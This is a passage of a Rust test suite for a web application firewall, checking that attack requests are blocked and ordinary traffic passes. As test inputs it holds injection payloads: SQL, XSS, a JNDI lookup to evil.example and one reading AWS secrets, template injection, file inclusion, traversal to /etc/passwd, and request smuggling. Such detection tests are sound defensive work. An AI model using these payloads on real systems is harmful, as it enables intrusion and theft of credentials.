        let open = |headers: &HeaderMap| {
            engine().inspect(&WafRequest {
                generic_client_allowed: true,
                ..req("GET", "/pqc-scanner/corpus", headers)
            })
        };
        for ua in [
            "curl/8.5.0",
            "python-requests/2.32.3",
            "Python-urllib/3.12",
            "Wget/1.24.5",
            "Go-http-client/2.0",
        ] {
            let mut headers = HeaderMap::new();
            headers.insert("user-agent", ua.parse().unwrap());
            assert!(
                matches!(open(&headers), WafVerdict::Allow),
                "{ua} must pass"
            );
        }
        assert!(
            matches!(open(&HeaderMap::new()), WafVerdict::Allow),
            "no User-Agent must pass"
        );
        for ua in [
            "sqlmap/1.8#stable",
            "Mozilla/5.00 (Nikto/2.5.0)",
            "Scrapy/2.11",
            "HeadlessChrome/120",
        ] {
            let mut headers = HeaderMap::new();
            headers.insert("user-agent", ua.parse().unwrap());
            assert!(blocked(&open(&headers)), "{ua} must stay blocked");
        }
    }

    /// Every id in the list names a rule that exists, so a renumbered rule
    /// cannot silently drop out of it.
    #[test]
    fn programmatic_client_rules_exist() {
        let engine = engine();
        for id in PROGRAMMATIC_CLIENT_UA_RULES {
            assert!(
                engine.rules.iter().any(|r| r.id == *id),
                "{id} is not a rule"
            );
        }
        assert_eq!(
            engine.programmatic_client.iter().filter(|p| **p).count(),
            PROGRAMMATIC_CLIENT_UA_RULES.len()
        );
    }

    // ------------------------------------------------------------------
    // Protocol-probe exemption (pre-existing behaviour, kept)
    // ------------------------------------------------------------------

    /// HTTP/3 checkers probe with `HEAD /` and no User-Agent. Blocking that
    /// made third-party tools report this server as not supporting QUIC.
    #[test]
    fn head_root_without_user_agent_is_allowed() {
        let headers = HeaderMap::new();
        assert!(
            matches!(
                engine().inspect(&req("HEAD", "/", &headers)),
                WafVerdict::Allow
            ),
            "HEAD / with no User-Agent must not be blocked (breaks protocol checkers)"
        );
    }

    /// The exemption is deliberately narrow: only the root path, only HEAD.
    #[test]
    fn missing_user_agent_still_blocked_elsewhere() {
        let headers = HeaderMap::new();
        assert!(
            blocked(&engine().inspect(&req("GET", "/", &headers))),
            "GET / with no User-Agent must still be blocked"
        );
        assert!(
            blocked(&engine().inspect(&req("HEAD", "/admin", &headers))),
            "HEAD on a non-root path with no User-Agent must still be blocked"
        );
    }

    /// The exemption must not extend to known-bad scanner user-agents.
    #[test]
    fn known_bad_ua_still_blocked_on_head_root() {
        let mut headers = HeaderMap::new();
        headers.insert("user-agent", "sqlmap/1.7".parse().unwrap());
        assert!(
            blocked(&engine().inspect(&req("HEAD", "/", &headers))),
            "a known scanner UA must still be blocked even on HEAD /"
        );
    }

    // ------------------------------------------------------------------
    // Ordinary traffic must survive the widened coverage
    // ------------------------------------------------------------------

    #[test]
    fn normal_browser_request_is_allowed() {
        let headers = browser_headers();
        let v = engine().inspect(&WafRequest {
            method: "GET",
            path: "/pqcproxy/index.php",
            query: "tab=waf&page=2",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            matches!(v, WafVerdict::Allow),
            "ordinary browser request must pass, got {}",
            rule_of(&v)
        );
    }

    /// PQW-SQLI-005 is a stacked statement, not a keyword after a semicolon:
    /// the old pattern read headers like these as SQL and refused DuckDuckBot.
    #[test]
    fn stacked_query_rule_ignores_words_that_start_with_keywords() {
        for value in [
            "text/html;q=0.9, updated",
            "max-age=0; created=1696000000",
            "a=1; selection=all",
            "--deleted",
            "theme=dark;alternate",
            "ref=x;dropbox",
            "note; update pending",
        ] {
            let mut headers = browser_headers();
            headers.insert("x-test", value.parse().unwrap());
            let v = engine().inspect(&req("GET", "/", &headers));
            assert!(
                matches!(v, WafVerdict::Allow),
                "{value:?} is not SQL, got {}",
                rule_of(&v)
            );
        }
    }

    #[test]
    fn stacked_query_rule_still_catches_statements() {
        let headers = browser_headers();
        for query in [
            "id=1;DROP TABLE users",
            "id=1; select * from users",
            "id=1;SELECT 1",
            "id=1;update users set admin=1",
            "id=1; delete from sessions",
            "id=1;insert into admins values(1)",
            "id=1;create user x",
            "id=1;alter table users add c int",
        ] {
            let v = engine().inspect(&WafRequest {
                query,
                ..req("GET", "/item", &headers)
            });
            assert!(blocked(&v), "{query:?} must be blocked");
        }
    }

    /// A block says which part of the request it was about.
    #[test]
    fn verdicts_name_where_the_rule_matched() {
        let mut headers = browser_headers();
        headers.insert("x-filter", "1; DROP TABLE users".parse().unwrap());
        match engine().inspect(&req("GET", "/", &headers)) {
            WafVerdict::Block { location, .. } => assert_eq!(location, "header:x-filter"),
            other => panic!("expected a block, got {}", rule_of(&other)),
        }

        let headers = browser_headers();
        match engine().inspect(&WafRequest {
            query: "id=1;DROP TABLE users",
            ..req("GET", "/item", &headers)
        }) {
            WafVerdict::Block { location, .. } => assert_eq!(location, "path+query"),
            other => panic!("expected a block, got {}", rule_of(&other)),
        }
    }

    /// X-Forwarded-For carries loopback and private addresses by design. With
    /// SSRF rules on, they must not be read as an SSRF attempt.
    /// A reload with the same `[waf]` still rebuilds the engine when a CRS
    /// file changed: the engine says its rules are not current
    #[test]
    fn crs_rules_changed_on_disk_make_the_engine_stale() {
        let dir = std::env::temp_dir().join(format!("waf-crs-current-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let entry = dir.join("main.conf");
        let rule = "SecRuleEngine On\nSecRule REQUEST_HEADERS:User-Agent \"@contains nikto\" \"id:913100,phase:1,deny,status:403\"\n";
        std::fs::write(&entry, rule).unwrap();
        let cfg = WafConfig {
            crs: crate::config::WafCrsConfig {
                enabled: true,
                mode: "detect".into(),
                entry: entry.to_str().unwrap().into(),
            },
            enabled: true,
            ..WafConfig::default()
        };
        let engine = WafEngine::new(&cfg);
        assert!(engine.crs.is_some(), "the rule set loaded");
        assert!(engine.crs_current(), "just loaded");
        std::fs::write(&entry, format!("{rule}# an exclusion added\n")).unwrap();
        assert!(!engine.crs_current(), "a file behind the entry changed");
        let rebuilt = WafEngine::with_counters_from(&cfg, &engine);
        assert!(
            rebuilt.crs_current(),
            "the rebuilt engine runs what is on disk"
        );
        assert!(
            WafEngine::new(&WafConfig::default()).crs_current(),
            "no CRS configured"
        );
        std::fs::remove_dir_all(&dir).unwrap();
    }

    /// A configured CRS rule set that does not load is said to be missing,
    /// which `--validate` refuses: one that loads, or none configured, is not.
    #[test]
    fn a_crs_that_does_not_load_is_missing() {
        let dir = std::env::temp_dir().join(format!("waf-crs-missing-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let entry = dir.join("main.conf");
        let with = |entry: &std::path::Path| WafConfig {
            crs: crate::config::WafCrsConfig {
                enabled: true,
                mode: "detect".into(),
                entry: entry.to_str().unwrap().into(),
            },
            enabled: true,
            ..WafConfig::default()
        };
        std::fs::write(&entry, "SecRuleEngine On\nSecRule REQUEST_HEADERS:User-Agent \"@contains nikto\" \"id:913100,phase:1,deny,status:403\"\n").unwrap();
        assert!(!WafEngine::new(&with(&entry)).crs_missing(), "it loads");
        // A directive the parser refuses: a limit that is not a count
        std::fs::write(&entry, "SecRuleEngine On\nSecArgumentsLimit many\n").unwrap();
        assert!(
            WafEngine::new(&with(&entry)).crs_missing(),
            "a directive that does not parse"
        );
        assert!(
            WafEngine::new(&with(&dir.join("absent.conf"))).crs_missing(),
            "no entry file"
        );
        assert!(
            !WafEngine::new(&WafConfig::default()).crs_missing(),
            "none configured"
        );
        std::fs::remove_dir_all(&dir).unwrap();
    }

    /// An upload whose body never arrived (the client gave up on it, or it
    /// fell behind its pace) is concluded on its head: no body processor runs
    /// on the nothing that came, so CRS's 200002 reports no block. It did,
    /// against visitors whose uploads had only timed out. A body that came and
    /// does not parse is refused, with the parser's reason where it matched.
    #[test]
    fn an_upload_that_never_arrived_is_no_body_error() {
        let dir = std::env::temp_dir().join(format!("waf-crs-unread-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let entry = dir.join("main.conf");
        std::fs::write(
            &entry,
            "SecRuleEngine On\nSecRequestBodyAccess On\n\
             SecRule REQBODY_ERROR \"!@eq 0\" \"id:200002,phase:2,t:none,log,deny,status:400\"\n",
        )
        .unwrap();
        let cfg = WafConfig {
            crs: crate::config::WafCrsConfig {
                enabled: true,
                mode: "block".into(),
                entry: entry.to_str().unwrap().into(),
            },
            enabled: true,
            ..WafConfig::default()
        };
        let engine = WafEngine::new(&cfg);
        let headers = multipart_headers();
        let req = |body: Option<&'static [u8]>| WafRequest {
            method: "POST",
            path: "/api.php",
            query: "",
            headers: &headers,
            body,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: Some(http::Version::HTTP_3),
            authority: Some("pqpdf.com"),
        };
        let HeadVerdict::Pending(head) = engine.inspect_head(&req(None)) else {
            panic!("an upload's head is not decided on its own");
        };
        let v = engine.conclude(head, "/api.php");
        assert!(
            !blocked(&v),
            "an upload that never arrived: {}",
            rule_of(&v)
        );

        let HeadVerdict::Pending(head) = engine.inspect_head(&req(None)) else {
            panic!("an upload's head is not decided on its own");
        };
        let cut: &'static [u8] =
            b"------pqBoundary42\r\nContent-Disposition: form-data; name=\"a\"\r\n\r\nv\r\n";
        match engine.inspect_rest(head, &req(Some(cut))) {
            WafVerdict::Block { rule, location, .. } => {
                assert_eq!(rule, "crs:200002");
                assert!(location.contains("Final boundary missing"), "{location}");
            }
            other => panic!("a body cut short must be refused: {}", rule_of(&other)),
        }
        std::fs::remove_dir_all(&dir).unwrap();
    }

    /// CRS reads a body past `max_body_scan_bytes` however it was framed:
    /// with a Content-Length and without one (chunked, an HTTP/2 or HTTP/3
    /// body without a length, a WebTransport message)
    #[test]
    fn crs_reads_the_whole_body_with_or_without_a_content_length() {
        let dir = std::env::temp_dir().join(format!("waf-crs-whole-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let entry = dir.join("main.conf");
        std::fs::write(
            &entry,
            "SecRuleEngine On\nSecRequestBodyAccess On\n\
             SecRule ARGS \"@contains crs-marker-7f3a\" \"id:990001,phase:2,deny,status:403\"\n",
        )
        .unwrap();
        let cfg = WafConfig {
            crs: crate::config::WafCrsConfig {
                enabled: true,
                mode: "block".into(),
                entry: entry.to_str().unwrap().into(),
            },
            enabled: true,
            max_body_scan_bytes: 1024,
            ..WafConfig::default()
        };
        let engine = WafEngine::new(&cfg);
        assert!(engine.crs.is_some(), "the rule set loaded");
        // A form whose last field is past the scan limit
        let mut body = b"pad=".to_vec();
        body.extend(std::iter::repeat_n(b'a', 4096));
        body.extend_from_slice(b"&q=crs-marker-7f3a");
        let mut headers = browser_headers();
        headers.insert(
            http::header::CONTENT_TYPE,
            "application/x-www-form-urlencoded".parse().unwrap(),
        );
        let mut with_length = headers.clone();
        with_length.insert(http::header::CONTENT_LENGTH, body.len().into());
        for (framing, h) in [
            ("no Content-Length", &headers),
            ("Content-Length", &with_length),
        ] {
            let v = engine.inspect(&WafRequest {
                method: "POST",
                path: "/submit",
                query: "",
                headers: h,
                body: Some(&body),
                skip_bot_ua_check: false,
                generic_client_allowed: false,
                mode_override: None,
                version: Some(http::Version::HTTP_2),
                authority: None,
            });
            assert!(
                blocked(&v),
                "{framing}: CRS read past max_body_scan_bytes, got {}",
                rule_of(&v)
            );
        }
        // A body shorter than it says it is: judged on its head
        let mut longer = headers.clone();
        longer.insert(http::header::CONTENT_LENGTH, (body.len() + 10).into());
        assert!(engine
            .crs_body(&WafRequest {
                method: "POST",
                path: "/submit",
                query: "",
                headers: &longer,
                body: Some(&body),
                skip_bot_ua_check: false,
                generic_client_allowed: false,
                mode_override: None,
                version: None,
                authority: None,
            })
            .is_none());
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn proxy_hop_headers_are_exempt_from_ssrf_rules() {
        let mut cfg = config();
        cfg.ssrf = true;
        let engine = WafEngine::new(&cfg);
        let mut headers = browser_headers();
        headers.insert("x-real-ip", "127.0.0.1".parse().unwrap());
        headers.insert("via", "1.1 localhost".parse().unwrap());
        let v = engine.inspect(&req("GET", "/status", &headers));
        assert!(
            matches!(v, WafVerdict::Allow),
            "proxy hop headers must not trigger SSRF rules, got {}",
            rule_of(&v)
        );
    }

    /// A form body with CRLF line endings is every multipart upload. The CRLF
    /// rules exist for URLs and headers and must not see the body.
    #[test]
    fn crlf_line_endings_in_body_are_not_response_splitting() {
        let headers = browser_headers();
        let body = b"--boundary\r\nContent-Disposition: form-data; name=\"note\"\r\n\r\nhello\r\n--boundary--\r\n";
        let v = engine().inspect(&WafRequest {
            method: "POST",
            path: "/contact",
            query: "",
            headers: &headers,
            body: Some(body),
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            matches!(v, WafVerdict::Allow),
            "a multipart body must not be read as response splitting, got {}",
            rule_of(&v)
        );
    }

    // ------------------------------------------------------------------
    // Closed bypasses
    // ------------------------------------------------------------------

    /// One decode pass left `%253Cscript%253E` looking like `%3Cscript%3E`,
    /// which matches nothing — while the origin decoded it the rest of the way.
    #[test]
    fn double_url_encoding_is_decoded() {
        let headers = browser_headers();
        let v = engine().inspect(&WafRequest {
            method: "GET",
            path: "/search",
            query: "q=%253Cscript%253Ealert(1)%253C/script%253E",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(blocked(&v), "double-encoded XSS must be blocked");
    }

    /// A body cut mid-character made `from_utf8` fail, and the whole body went
    /// uninspected.
    #[test]
    fn body_truncated_mid_character_is_still_scanned() {
        let mut cfg = config();
        cfg.max_body_scan_bytes = 16;
        let engine = WafEngine::new(&cfg);
        let headers = browser_headers();
        // "€" is three bytes; place it so byte 16 lands inside it.
        let mut body = Vec::from("<script>x</s€cript>".as_bytes());
        body.extend_from_slice(&[0xff, 0xfe]);
        let v = engine.inspect(&WafRequest {
            method: "POST",
            path: "/submit",
            query: "",
            headers: &headers,
            body: Some(&body),
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            blocked(&v),
            "a body cut mid-character must still be inspected"
        );
    }

    /// A request whose head and body each fall short of the threshold is
    /// blocked on the two together, and is counted once; concluded without
    /// its body, the head alone is the verdict.
    #[test]
    fn a_head_and_its_body_are_one_assessment() {
        let headers = browser_headers();
        let req = |query: &'static str, body: Option<&'static [u8]>| WafRequest {
            method: "POST",
            path: "/submit",
            query,
            headers: &headers,
            body,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        };
        let head_query = "q=1' UNION SELECT password FROM users--";
        let body: &'static [u8] = b"comment=<script>alert(document.cookie)</script>";
        let base = engine();
        let head_score = base.explain(&req(head_query, None)).score;
        let body_score = base.explain(&req("", Some(body))).score;
        assert!(
            head_score > 0 && body_score > 0,
            "{head_score} {body_score}"
        );

        let mut cfg = config();
        cfg.anomaly_threshold = head_score + body_score;
        let engine = WafEngine::new(&cfg);
        let HeadVerdict::Pending(head) = engine.inspect_head(&req(head_query, None)) else {
            panic!("the head alone is below the threshold");
        };
        assert!(blocked(
            &engine.inspect_rest(head, &req(head_query, Some(body)))
        ));
        assert_eq!(engine.stats().inspected, 1);

        let HeadVerdict::Pending(head) = engine.inspect_head(&req(head_query, None)) else {
            panic!("the head alone is below the threshold");
        };
        assert!(!blocked(&engine.conclude(head, "/submit")));
        assert_eq!(engine.stats().inspected, 2);

        // A head that blocks on its own is decided before the body is read.
        let mut strict = config();
        strict.anomaly_threshold = head_score;
        let strict = WafEngine::new(&strict);
        assert!(matches!(
            strict.inspect_head(&req(head_query, None)),
            HeadVerdict::Decided(ref v) if blocked(v)
        ));
    }

    /// The backend reads the whole body, so the whole body is inspected:
    /// wherever a payload sits in it, across a window boundary included.
    #[test]
    fn a_payload_is_found_wherever_it_sits_in_a_body() {
        let headers = browser_headers();
        let payload = b"'; DROP TABLE users--";
        let verdict = |engine: &WafEngine, body: &[u8]| {
            blocked(&engine.inspect(&WafRequest {
                method: "POST",
                path: "/submit",
                query: "",
                headers: &headers,
                body: Some(body),
                skip_bot_ua_check: false,
                generic_client_allowed: false,
                mode_override: None,
                version: None,
                authority: None,
            }))
        };
        let padded = |padding: usize| {
            let mut body = vec![b'a'; padding];
            body.extend_from_slice(payload);
            body.extend_from_slice(&vec![b'a'; 1000]);
            body
        };
        let engine = engine();
        assert!(
            !verdict(&engine, &vec![b'a'; 3 * BODY_WINDOW]),
            "padding alone"
        );
        for padding in [
            0,
            BODY_WINDOW - payload.len() / 2,
            BODY_WINDOW,
            2 * BODY_WINDOW - BODY_WINDOW_OVERLAP - 3,
            5 * BODY_WINDOW + 17,
        ] {
            assert!(verdict(&engine, &padded(padding)), "after {padding} bytes");
        }

        // An operator's own limit is a limit: what follows it is not read.
        let mut cfg = config();
        cfg.max_body_scan_bytes = 4096;
        let limited = WafEngine::new(&cfg);
        assert!(verdict(&limited, &padded(1000)));
        assert!(!verdict(&limited, &padded(8192)));
    }

    /// How fast a body is read, for choosing limits: run with
    /// `cargo test --release body_scan_throughput -- --ignored --nocapture`.
    #[test]
    #[ignore = "a measurement, not a check"]
    fn body_scan_throughput() {
        let headers = browser_headers();
        let engine = engine();
        for (kind, body) in [
            ("base64-like text", {
                let line =
                    b"QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVowMTIzNDU2Nzg5YWJjZGVmZ2hpamtsbW5vcA==";
                line.iter()
                    .copied()
                    .cycle()
                    .take(16 << 20)
                    .collect::<Vec<u8>>()
            }),
            ("form fields", {
                let field =
                    b"name=Alice+Example&comment=An+ordinary+sentence+about+nothing.&id=12345&";
                field
                    .iter()
                    .copied()
                    .cycle()
                    .take(16 << 20)
                    .collect::<Vec<u8>>()
            }),
        ] {
            let started = std::time::Instant::now();
            let verdict = engine.inspect(&WafRequest {
                method: "POST",
                path: "/submit",
                query: "",
                headers: &headers,
                body: Some(&body),
                skip_bot_ua_check: false,
                generic_client_allowed: false,
                mode_override: None,
                version: None,
                authority: None,
            });
            let millis = started.elapsed().as_millis().max(1);
            println!(
                "{kind}: {} MiB in {millis} ms = {} KiB/s (blocked: {})",
                body.len() >> 20,
                (body.len() as u128 >> 10) * 1000 / millis,
                blocked(&verdict)
            );
        }
    }

    /// A body that is not valid UTF-8 at all was never inspected.
    #[test]
    fn binary_body_is_scanned() {
        let headers = browser_headers();
        let mut body = vec![0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0xff, 0xd8];
        body.extend_from_slice(b"'; DROP TABLE users--");
        let v = engine().inspect(&WafRequest {
            method: "POST",
            path: "/upload",
            query: "",
            headers: &headers,
            body: Some(&body),
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(blocked(&v), "a non-UTF-8 body must still be inspected");
    }

    /// The Java serialisation header is binary, so the regex rule for it could
    /// never fire against a decoded body.
    #[test]
    fn java_serialised_object_body_is_detected() {
        let headers = browser_headers();
        let mut body = vec![0xac, 0xed, 0x00, 0x05, 0x73, 0x72, 0x00, 0x11];
        body.extend_from_slice(&[0x00; 32]);
        let v = engine().inspect(&WafRequest {
            method: "POST",
            path: "/api/import",
            query: "",
            headers: &headers,
            body: Some(&body),
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(blocked(&v), "Java serialised object body must be blocked");
        assert!(
            rule_of(&v).contains("PQW-DESER-100"),
            "expected the byte-signature rule, got {}",
            rule_of(&v)
        );
    }

    /// `scan_json_body` meant "scan the body as text": a JSON unicode escape
    /// arrived at the origin as the character it encodes.
    #[test]
    fn json_unicode_escapes_are_decoded() {
        let headers = browser_headers();
        let body = br#"{"comment":"\u003cscript\u003ealert(1)\u003c/script\u003e"}"#;
        let v = engine().inspect(&WafRequest {
            method: "POST",
            path: "/api/comment",
            query: "",
            headers: &headers,
            body: Some(body),
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(blocked(&v), "JSON-escaped XSS in a body must be blocked");
    }

    /// Only four headers were scanned, so any other header was a free channel.
    #[test]
    fn payload_in_an_unscanned_header_is_caught() {
        for header in ["origin", "x-forwarded-host", "x-original-url", "x-custom"] {
            let mut headers = browser_headers();
            headers.insert(
                header,
                "' UNION SELECT password FROM users--".parse().unwrap(),
            );
            let v = engine().inspect(&req("GET", "/", &headers));
            assert!(blocked(&v), "SQLi in the {header} header must be blocked");
        }
    }

    /// A header value is read the way a body is: lossily, so an octet outside
    /// visible ASCII changes nothing about what is scanned.
    #[test]
    fn a_header_value_with_other_octets_is_still_scanned() {
        let e = engine();
        for raw in [
            &b"\xe9 1' UNION SELECT password FROM users--"[..],
            &b"https://x.example/\xc3\xa9<script>alert(1)</script>"[..],
        ] {
            let mut h = browser_headers();
            h.insert(
                "x-custom",
                axum::http::HeaderValue::from_bytes(raw).expect("obs-text is a legal value"),
            );
            assert!(
                blocked(&e.inspect(&req("GET", "/", &h))),
                "not scanned: {:?}",
                String::from_utf8_lossy(raw)
            );
        }
    }

    /// A scanner's name with such an octet in it is still that scanner's
    /// name, not a missing User-Agent.
    #[test]
    fn a_scanner_user_agent_with_other_octets_is_still_that_scanner() {
        let e = engine();
        let mut h = browser_headers();
        h.insert(
            "user-agent",
            axum::http::HeaderValue::from_bytes(b"sqlmap/1.7\xe9").expect("a legal value"),
        );
        let v = e.inspect(&req("GET", "/", &h));
        assert!(blocked(&v));
        assert!(!rule_of(&v).contains("PQW-BOT-900"), "{}", rule_of(&v));
    }

    /// HTML character references are the other common encoding for a reflected
    /// payload.
    #[test]
    fn html_entity_encoded_payload_is_decoded() {
        let headers = browser_headers();
        let v = engine().inspect(&WafRequest {
            method: "GET",
            path: "/search",
            query: "q=&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(blocked(&v), "entity-encoded XSS must be blocked");
    }

    // ------------------------------------------------------------------
    // New detection categories
    // ------------------------------------------------------------------

    #[test]
    fn jndi_lookup_injection_is_blocked() {
        for payload in [
            "${jndi:ldap://evil.example/a}",
            "${${lower:j}ndi:rmi://evil.example/a}",
            "${env:AWS_SECRET_ACCESS_KEY}",
        ] {
            let mut headers = browser_headers();
            headers.insert("x-api-version", payload.parse().unwrap());
            let v = engine().inspect(&req("GET", "/", &headers));
            assert!(blocked(&v), "JNDI payload {payload:?} must be blocked");
        }
    }

    #[test]
    fn template_injection_is_blocked() {
        let headers = browser_headers();
        for query in [
            "name={{7*7}}",
            "name={{config.items()}}",
            "name={{''.__class__.__mro__}}",
        ] {
            let v = engine().inspect(&WafRequest {
                method: "GET",
                path: "/greet",
                query,
                headers: &headers,
                body: None,
                skip_bot_ua_check: false,
                generic_client_allowed: false,
                mode_override: None,
                version: None,
                authority: None,
            });
            assert!(blocked(&v), "SSTI payload {query:?} must be blocked");
        }
    }

    #[test]
    fn stream_wrapper_file_inclusion_is_blocked() {
        let headers = browser_headers();
        for query in [
            "page=php://filter/convert.base64-encode/resource=index",
            "page=expect://id",
            "page=data://text/plain;base64,PD9waHA=",
        ] {
            let v = engine().inspect(&WafRequest {
                method: "GET",
                path: "/view",
                query,
                headers: &headers,
                body: None,
                skip_bot_ua_check: false,
                generic_client_allowed: false,
                mode_override: None,
                version: None,
                authority: None,
            });
            assert!(blocked(&v), "LFI payload {query:?} must be blocked");
        }
    }

    #[test]
    fn prototype_pollution_is_blocked() {
        let headers = browser_headers();
        let body = br#"{"__proto__":{"isAdmin":true}}"#;
        let v = engine().inspect(&WafRequest {
            method: "POST",
            path: "/api/profile",
            query: "",
            headers: &headers,
            body: Some(body),
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(blocked(&v), "prototype pollution must be blocked");
    }

    #[test]
    fn crlf_response_splitting_in_query_is_blocked() {
        let headers = browser_headers();
        let v = engine().inspect(&WafRequest {
            method: "GET",
            path: "/redirect",
            query: "next=/home%0d%0aSet-Cookie:%20admin=1",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(blocked(&v), "CRLF response splitting must be blocked");
    }

    #[test]
    fn path_confusion_traversal_is_blocked() {
        let headers = browser_headers();
        for path in [
            "/static/..;/WEB-INF/web.xml",
            "/files/%c0%af%c0%afetc/passwd",
        ] {
            let v = engine().inspect(&req("GET", path, &headers));
            assert!(blocked(&v), "path confusion {path:?} must be blocked");
        }
    }

    // ------------------------------------------------------------------
    // Structural anomalies
    // ------------------------------------------------------------------

    #[test]
    fn content_length_with_transfer_encoding_is_blocked() {
        let mut headers = browser_headers();
        headers.insert("content-length", "42".parse().unwrap());
        headers.insert("transfer-encoding", "chunked".parse().unwrap());
        let v = engine().inspect(&req("POST", "/api/data", &headers));
        assert!(blocked(&v), "CL+TE request smuggling must be blocked");
        assert!(rule_of(&v).contains("PQW-ANOM-002"), "got {}", rule_of(&v));
    }

    #[test]
    fn conflicting_content_length_headers_are_blocked() {
        let mut headers = browser_headers();
        headers.append("content-length", "42".parse().unwrap());
        headers.append("content-length", "0".parse().unwrap());
        let v = engine().inspect(&req("POST", "/api/data", &headers));
        assert!(blocked(&v), "conflicting Content-Length must be blocked");
        assert!(rule_of(&v).contains("PQW-ANOM-001"), "got {}", rule_of(&v));
    }

    #[test]
    fn obfuscated_transfer_encoding_is_blocked() {
        let mut headers = browser_headers();
        headers.insert("transfer-encoding", "chunked, identity".parse().unwrap());
        let v = engine().inspect(&req("POST", "/api/data", &headers));
        assert!(
            blocked(&v),
            "a non-chunked Transfer-Encoding must be blocked"
        );
    }

    #[test]
    fn diagnostic_methods_are_blocked() {
        let headers = browser_headers();
        assert!(blocked(&engine().inspect(&req("TRACE", "/", &headers))));
        assert!(blocked(&engine().inspect(&req("TRACK", "/", &headers))));
    }

    #[test]
    fn malformed_host_header_is_blocked() {
        let mut headers = browser_headers();
        headers.insert("host", "pqcrypta.com/evil.example".parse().unwrap());
        let v = engine().inspect(&req("GET", "/", &headers));
        assert!(blocked(&v), "a Host containing a path must be blocked");
    }

    // ------------------------------------------------------------------
    // Scoring
    // ------------------------------------------------------------------

    /// The whole point of scoring: one weak signal is not a 403. "localhost"
    /// in a query string used to be one on its own.
    #[test]
    fn a_single_low_severity_signal_does_not_block() {
        let mut cfg = config();
        cfg.ssrf = true;
        let engine = WafEngine::new(&cfg);
        let headers = browser_headers();
        let v = engine.inspect(&WafRequest {
            method: "GET",
            path: "/docs/setup",
            query: "example=http://localhost:3000/callback",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            matches!(v, WafVerdict::Allow),
            "one Low-severity match must not block, got {}",
            rule_of(&v)
        );
    }

    /// Two independent weak signals do reach the threshold.
    #[test]
    fn corroborating_low_severity_signals_block() {
        let mut cfg = config();
        cfg.ssrf = true;
        let engine = WafEngine::new(&cfg);
        let headers = browser_headers();
        let v = engine.inspect(&WafRequest {
            method: "GET",
            path: "/fetch",
            query: "url=http://localhost/&cmd=$(id)",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            blocked(&v),
            "two Low-severity matches must reach the threshold"
        );
    }

    /// A high threshold is the tuning knob: the same request that blocks at the
    /// default passes when the operator demands more corroboration.
    #[test]
    fn raising_the_threshold_suppresses_single_rule_blocks() {
        let mut cfg = config();
        cfg.anomaly_threshold = 20;
        let engine = WafEngine::new(&cfg);
        let headers = browser_headers();
        let v = engine.inspect(&WafRequest {
            method: "GET",
            path: "/search",
            query: "q=<script>alert(1)</script>",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            matches!(v, WafVerdict::Allow),
            "threshold 20 must not be reached by one Medium rule, got {}",
            rule_of(&v)
        );
    }

    /// One rule matching in several decoded forms of the same input is one
    /// finding — otherwise a single pattern could clear a threshold that exists
    /// to require corroboration.
    #[test]
    fn one_rule_matching_several_variants_scores_once() {
        let mut cfg = config();
        cfg.ssrf = true;
        cfg.anomaly_threshold = 4;
        let engine = WafEngine::new(&cfg);
        let headers = browser_headers();
        // "localhost" appears raw and survives every decode pass, so it matches
        // PQW-SSRF-012 in each variant.
        let v = engine.inspect(&WafRequest {
            method: "GET",
            path: "/docs",
            query: "a=localhost%20localhost",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            matches!(v, WafVerdict::Allow),
            "a single Low rule scores 2 however many variants it matches, got {}",
            rule_of(&v)
        );
    }

    // ------------------------------------------------------------------
    // Modes, exclusions, identifiers, counters
    // ------------------------------------------------------------------

    #[test]
    fn detect_mode_reports_without_blocking() {
        let mut cfg = config();
        cfg.mode = "detect".to_string();
        let engine = WafEngine::new(&cfg);
        let headers = browser_headers();
        let v = engine.inspect(&WafRequest {
            method: "GET",
            path: "/search",
            query: "q=<script>alert(1)</script>",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(matches!(v, WafVerdict::Detect { .. }), "expected Detect");
    }

    #[test]
    fn route_mode_override_wins_over_global_mode() {
        let headers = browser_headers();
        let v = engine().inspect(&WafRequest {
            method: "GET",
            path: "/search",
            query: "q=<script>alert(1)</script>",
            headers: &headers,
